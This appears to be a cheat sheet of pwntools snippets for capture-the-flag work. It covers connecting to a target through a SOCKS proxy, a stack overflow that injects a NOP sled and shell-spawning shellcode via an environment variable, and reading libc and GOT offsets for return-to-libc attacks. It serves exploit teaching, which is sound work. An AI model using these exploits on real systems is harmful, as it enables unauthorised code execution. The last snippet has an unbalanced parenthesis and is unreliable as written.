Code snippets for useful performing useful tasks using the [pwntools CTF framework](https://github.com/Gallopsled/pwntools). API documentation [here](https://docs.pwntools.com/en/stable/).

#### Connect to a remote server through a local SOCKS proxy
---

```python
# Check arg count
if len(sys.argv) < 4:
    print("Usage: ./%s [local_proxy_port] [target_server] [target_port]" % sys.argv[0])
    sys.exit()

# Load args
local_proxy_port, target_server, target_port = int(sys.argv[1]), sys.argv[2], int(sys.argv[3])

# Setup context
context.log_level = 'error'
context.proxy = (socks.SOCKS5, 'localhost', local_proxy_port) 
context(arch='i386', os='linux')

# Connect
target = remote(target_server, target_port)
```

#### Inject a NOP sled to shellcode in an environment variable
---

```python
# Configure
ENV_GUESS_ADDR = 0xff9908a3
DIST_INPUT_BUF_START_TO_RET_ADDR = 256
NOP_COUNT = 100000

# Build
shellcode = asm(pwnlib.shellcraft.i386.linux.sh())
target = process("./vuln_binary", env={"nop_to_shellcode": "\x90" * NOP_COUNT + shellcode})
payload = ("\xFF" * DIST_INPUT_BUF_START_TO_RET_ADDR) + p32(ENV_GUESS_ADDR)

# Run single attempt (alternative: loop with shell functionality test)
target.sendline(payload)
target.interactive()
```

#### Extract symbol info from an ELF
---

```python
# Read libc offsets
libc = ELF("libc.so.6")
puts_offset = libc.symbols['puts']
system_offset = libc.symbols['system']
binsh_offset = libc.search("/bin/sh").next()

# Read a GOT entry
target_binary = ELF("./vuln_binary")
puts_got_val = unpack(target_binary.read(target_binary.symbols['got.puts'], 4)
```
